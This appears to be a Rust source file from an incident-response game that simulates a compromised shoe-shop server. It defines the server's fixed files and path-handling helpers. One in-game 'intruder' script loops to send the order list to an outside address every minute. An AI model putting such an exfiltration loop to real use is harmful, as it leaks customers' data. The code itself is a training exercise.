//! The files of the simulated server. Only the two logs change.

pub const HOME: &str = "/home/guest";
pub const ACCESS_LOG: &str = "/var/log/access.log";
pub const AUTH_LOG: &str = "/var/log/auth.log";
const NOTES: &str = "/home/guest/notes.txt";
const INTRUDER_FILE: &str = "/tmp/.cache/sync";
const CONF: &str = "/etc/shop.conf";
const FILES: [&str; 5] = [NOTES, ACCESS_LOG, AUTH_LOG, INTRUDER_FILE, CONF];

const NOTES_TEXT: &str = "\
Welcome. This server runs a small shoe shop.
Something is wrong today. I don't know what, or how many things.
- Every request is in /var/log/access.log
- The programs that run are in 'ps', the open doors in 'ports'
- The whole office at 192.0.2.10 shares one address. They are customers!
Please keep the shop open while you fix it.";

const CONF_TEXT: &str = "\
port 443    the shop
port 8081   preview tool for the redesign. Remove when it is finished!";

const INTRUDER_TEXT: &str = "\
#!/bin/sh
# copies the order list somewhere else, again and again
while true; do send /data/orders 198.51.100.23; sleep 60; done";

/// The text of a file that never changes.
pub fn fixed(path: &str) -> Option<&'static str> {
    match path {
        NOTES => Some(NOTES_TEXT),
        INTRUDER_FILE => Some(INTRUDER_TEXT),
        CONF => Some(CONF_TEXT),
        _ => None,
    }
}

pub fn is_file(path: &str) -> bool {
    FILES.contains(&path)
}

/// Turns what the player typed into a full path, from the folder they are in.
pub fn resolve(folder: &str, path: &str) -> String {
    let full = match path.strip_prefix('~') {
        Some(rest) => format!("{HOME}/{rest}"),
        None if path.starts_with('/') => path.to_owned(),
        None => format!("{folder}/{path}"),
    };
    let mut parts = Vec::new();
    for part in full.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            _ => parts.push(part),
        }
    }
    format!("/{}", parts.join("/"))
}

/// What a folder contains, or `None` if it is not a folder.
pub fn children(folder: &str) -> Option<Vec<String>> {
    let prefix = format!("{}/", folder.trim_end_matches('/'));
    let mut names: Vec<_> = FILES
        .iter()
        .filter_map(|file| file.strip_prefix(&prefix))
        .map(|rest| match rest.split_once('/') {
            Some((name, _)) => format!("{name}/"),
            None => rest.to_owned(),
        })
        .collect();
    names.sort();
    names.dedup();
    (!names.is_empty()).then_some(names)
}
